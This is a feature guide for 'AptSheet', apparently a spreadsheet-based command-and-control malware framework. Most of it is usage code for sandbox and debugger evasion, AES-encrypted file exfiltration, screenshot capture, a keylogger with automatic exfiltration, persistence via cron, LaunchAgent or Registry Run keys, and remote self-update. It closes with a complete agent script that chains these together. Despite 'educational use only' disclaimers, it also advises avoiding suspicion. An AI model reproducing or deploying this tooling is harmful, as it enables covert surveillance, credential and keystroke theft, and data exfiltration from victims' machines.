# AptSheet - Enhanced Features Guide

This document describes the advanced features added to the AptSheet C2 framework.

## 📦 New Modules Overview

### 1. Code Obfuscation (`agent/obfuscation.py`)
Anti-detection and evasion techniques to avoid security tools.

### 2. AES Encryption (`common/crypto.py`)
Secure payload encryption for data exfiltration.

### 3. Screenshot Capture (`agent/modules/screenshot.py`)
Automated screen capture and exfiltration.

### 4. Keylogger (`agent/modules/keylogger.py`)
Keyboard input monitoring (educational purposes only).

### 5. Persistence (`agent/persistence.py`)
Survive system reboots using cron, LaunchAgent, or Registry.

### 6. Self-Update (`agent/self_update.py`)
Remote agent updates from C2.

### 7. Web UI Dashboard (`server/web_ui.py`)
Browser-based interface for managing C2 operations.

---

## 🔒 Code Obfuscation & Anti-Detection

### Features

- **VM/Sandbox Detection**: Detects if running in virtual machine
- **Debugger Detection**: Checks for attached debuggers
- **Sleep Evasion**: Detects if sleep calls are accelerated
- **String Obfuscation**: XOR encryption for config values
- **Anti-Analysis Wrapper**: Decorator to add checks to functions

### Usage

```python
from agent.obfuscation import AntiDetection, anti_analysis_wrapper

# Check if safe to execute
should_run, reason = AntiDetection.should_execute()
if not should_run:
    print(f"Blocked: {reason}")
    exit()

# Use as decorator
@anti_analysis_wrapper
def sensitive_function():
    # Will only execute if checks pass
    pass
```

### String Obfuscation

```python
from agent.obfuscation import StringObfuscation

# Obfuscate config
config = {"sheet_id": "123abc", "key": "secret"}
obfuscated = StringObfuscation.obfuscate_config(config, "password")

# Deobfuscate
original = StringObfuscation.deobfuscate_config(obfuscated, "password")
```

---

## 🔐 AES Encryption

### Features

- **AES-256-CBC Encryption**: Military-grade encryption
- **Key Management**: Automatic key generation and storage
- **Secure Payload Wrapper**: Easy integration with exfiltration

### Basic Usage

```python
from common.crypto import AESCrypto, SecurePayload

# Create crypto instance with password
crypto = AESCrypto(key="my_secret_password")

# Encrypt data
data = b"Secret information"
encrypted, iv = crypto.encrypt(data)

# Decrypt
decrypted = crypto.decrypt(encrypted, iv)
```

### Integration with Exfiltration

```python
from common.crypto import SecurePayload, KeyManager

# Initialize key manager
km = KeyManager()
crypto = km.get_crypto()

# Create secure payload
secure = SecurePayload(crypto)

# Encrypt for transmission
payload = secure.prepare_payload(b"Secret data")

# On C2 side: decrypt
extracted = secure.extract_payload(payload)
```

### File Encryption

```python
from common.crypto import encrypt_file_for_exfil, decrypt_payload

# Agent side: encrypt file
encrypted_payload, key = encrypt_file_for_exfil("secret.pdf", "password")

# C2 side: decrypt
decrypt_payload(encrypted_payload, key, "recovered_secret.pdf")
```

---

## 📸 Screenshot Capture

### Installation

```bash
pip install Pillow
```

### Usage

```python
from agent.modules.screenshot import ScreenCapture, ScreenshotExfiltrator

# Simple capture
capture = ScreenCapture()
img_data = capture.capture_screen()

# Compressed capture (smaller file size)
img_data = capture.capture_with_quality(quality=75)  # 1-100

# Integration with exfiltrator
screenshot_exfil = ScreenshotExfiltrator(exfiltrator)
session_id = screenshot_exfil.capture_and_exfil(quality=75)

# Capture at intervals
sessions = screenshot_exfil.capture_interval(interval=60, count=5)
```

### C2 Command

```bash
# Task agent to capture screenshot
python server/cli.py task <agent_id> screenshot
```

---

## ⌨️ Keylogger

### Installation

```bash
pip install pynput
```

### Usage

```python
from agent.modules.keylogger import Keylogger, KeyloggerExfiltrator

# Basic keylogger
logger = Keylogger()
logger.start()

# Run for specific duration
time.sleep(60)
logger.stop()

# Get log
log_content = logger.get_log()
print(log_content)

# Integration with C2
keylog_exfil = KeyloggerExfiltrator(exfiltrator)

# Start logging with auto-stop
keylog_exfil.start_logging(duration=300)  # 5 minutes

# Or start with auto-exfiltration
keylog_exfil.start_logging()
keylog_exfil.auto_exfil(interval=300)  # Exfil every 5 min
```

### C2 Command

```bash
# Task agent to start keylogging
python server/cli.py task <agent_id> keylog 300
```

---

## 🔄 Persistence Mechanisms

### Features

- **Linux/macOS**: Cron @reboot or LaunchAgent
- **Windows**: Registry Run key
- **Automatic**: Detects OS and uses appropriate method

### Usage

```python
from agent.persistence import PersistenceManager

# Initialize
pm = PersistenceManager()

# Check if installed
if pm.check_installed():
    print("Persistence already active")

# Install persistence
success, message = pm.install()
if success:
    print(f"Installed: {message}")

# Remove persistence
success, message = pm.remove()
```

### macOS LaunchAgent (More Reliable)

```python
from agent.persistence import LaunchAgentPersistence

lap = LaunchAgentPersistence()

# Install
success, msg = lap.install()

# Remove
success, msg = lap.remove()
```

### C2 Command

```bash
# Install persistence on agent
python server/cli.py task <agent_id> shell "python -c 'from agent.persistence import PersistenceManager; PersistenceManager().install()'"
```

---

## 🔄 Self-Update Mechanism

### Features

- **Remote Updates**: Push new agent code from C2
- **Automatic Backup**: Creates backup before update
- **Rollback Support**: Can revert to previous version
- **Hash Verification**: Ensures update integrity

### Update Workflow

**1. C2 Side: Prepare Update**

```python
import base64

# Read new agent code
with open("agent/agent.py", "rb") as f:
    new_code = f.read()

# Calculate hash
import hashlib
code_hash = hashlib.sha256(new_code).hexdigest()

# Encode for transmission
encoded = base64.b64encode(new_code).decode()

# Create task
args = f"{code_hash}|{encoded}"
python server/cli.py task <agent_id> update "{args}"
```

**2. Agent Side: Automatic**

The agent automatically:
- Checks for update tasks
- Downloads new code
- Verifies hash
- Creates backup
- Applies update
- Restarts

### Manual Update

```python
from agent.self_update import SelfUpdater

updater = SelfUpdater()

# Get current version
current = updater.get_current_version()
print(f"Current: {current[:8]}")

# Download and apply update
with open("new_agent.py", "rb") as f:
    update_data = f.read()

updater.download_update(update_data)
updater.apply_update()

# Rollback if needed
updater.rollback()
```

---

## 🌐 Web UI Dashboard

### Features

- **Real-time Dashboard**: Live agent status
- **Visual Interface**: Modern web UI
- **Agent Management**: Task agents via browser
- **File Management**: Download reconstructed files
- **Statistics**: Overview of C2 operations

### Installation

```bash
pip install Flask
```

### Starting Web UI

```bash
# Development
python server/web_ui.py

# Production (with gunicorn)
pip install gunicorn
gunicorn -w 4 -b 127.0.0.1:5000 server.web_ui:app
```

### Access

Open browser: `http://127.0.0.1:5000`

### API Endpoints

| Endpoint | Method | Description |
|----------|--------|-------------|
| `/` | GET | Dashboard UI |
| `/api/agents` | GET | List all agents |
| `/api/agent/<id>` | GET | Agent details |
| `/api/task/create` | POST | Create task |
| `/api/files` | GET | List files |
| `/api/files/<name>` | GET | Download file |
| `/api/stats` | GET | C2 statistics |

### API Examples

```bash
# Get all agents
curl http://127.0.0.1:5000/api/agents

# Get agent details
curl http://127.0.0.1:5000/api/agent/abc12345

# Create task
curl -X POST http://127.0.0.1:5000/api/task/create \
  -H "Content-Type: application/json" \
  -d '{"agent_id": "abc12345", "command": "sysinfo", "args": ""}'

# Get statistics
curl http://127.0.0.1:5000/api/stats
```

---

## 🚀 Quick Start with Enhanced Features

### 1. Install All Dependencies

```bash
pip install -r requirements.txt
```

### 2. Test Encryption

```python
python common/crypto.py
```

### 3. Test Obfuscation

```python
python agent/obfuscation.py
```

### 4. Test Screenshot

```python
python agent/modules/screenshot.py
```

### 5. Start Web UI

```bash
python server/web_ui.py
```

Access: `http://127.0.0.1:5000`

---

## 🔧 Integration Example

Complete agent with all enhanced features:

```python
#!/usr/bin/env python3
"""Enhanced agent with all features"""
import sys
from pathlib import Path
sys.path.append(str(Path(__file__).parent.parent))

from agent.agent import Agent
from agent.obfuscation import AntiDetection, anti_analysis_wrapper
from agent.persistence import PersistenceManager
from agent.modules.screenshot import ScreenshotExfiltrator
from agent.modules.keylogger import KeyloggerExfiltrator
from common.crypto import KeyManager

@anti_analysis_wrapper
def main():
    # Check if safe to run
    should_run, reason = AntiDetection.should_execute()
    if not should_run:
        print(f"[!] Blocked: {reason}")
        return

    # Initialize encryption
    km = KeyManager()
    crypto = km.get_crypto()

    # Initialize agent
    agent = Agent()
    agent.initialize()

    # Install persistence (optional)
    pm = PersistenceManager()
    if not pm.check_installed():
        success, msg = pm.install()
        print(f"[*] Persistence: {msg}")

    # Add enhanced capabilities
    screenshot_module = ScreenshotExfiltrator(agent.exfiltrator)
    keylog_module = KeyloggerExfiltrator(agent.exfiltrator)

    # Start agent
    agent.run_daemon()

if __name__ == '__main__':
    main()
```

---

## ⚠️ Security & Legal Warnings

### Educational Use Only

All enhanced features are for **authorized security research and education** only:

- ✅ Authorized penetration testing
- ✅ Security research in lab environments
- ✅ Red team exercises with permission
- ✅ Educational demonstrations
- ❌ Unauthorized access to systems
- ❌ Malicious use
- ❌ Privacy violations

### Best Practices

1. **Always get written authorization** before deployment
2. **Use in isolated lab environments** for testing
3. **Keep encryption keys secure**
4. **Rotate credentials regularly**
5. **Monitor API usage** to avoid suspicion
6. **Document all testing activities**
7. **Follow responsible disclosure** for findings

### Legal Considerations

- Unauthorized use may violate computer fraud laws
- Keylogging without consent violates privacy laws
- Always comply with local regulations
- Obtain proper authorization before testing

---

## 📚 Additional Resources

- [ARCHITECTURE.md](ARCHITECTURE.md) - Technical design
- [SETUP.md](SETUP.md) - Installation guide
- [README.md](README.md) - Project overview
- [QUICKSTART.md](QUICKSTART.md) - Quick setup

## 🆘 Troubleshooting

### "Module not found" errors

```bash
# Install missing dependencies
pip install cryptography Pillow pynput Flask
```

### Keylogger not working

On macOS, grant Accessibility permissions:
```
System Preferences → Security & Privacy → Privacy → Accessibility
```

### Screenshot fails

Ensure Pillow is installed:
```bash
pip install Pillow
```

### Web UI won't start

```bash
pip install Flask
```

---

## 📊 Performance Considerations

### Encryption Overhead

- AES encryption adds ~10-20% overhead to file size
- Use compression before encryption for better results

### Screenshot Size

- High quality (85+): 2-5 MB per screenshot
- Medium quality (50-75): 500KB-1MB
- Low quality (25-50): 100-500KB

### Keylogger Impact

- Minimal CPU usage (<1%)
- Memory: ~10-20MB
- Network: Periodic bursts during exfiltration

---

## 🎯 Best Practices

1. **Start Simple**: Test core features before adding enhancements
2. **Use Encryption**: Always encrypt sensitive data
3. **Monitor Resources**: Watch CPU, memory, and network usage
4. **Test in Lab**: Never test on production systems
5. **Document Everything**: Keep detailed logs of activities
6. **Stay Updated**: Regularly update dependencies

---

**Last Updated:** 2026-06-05
**Version:** 2.0 (Enhanced Features)
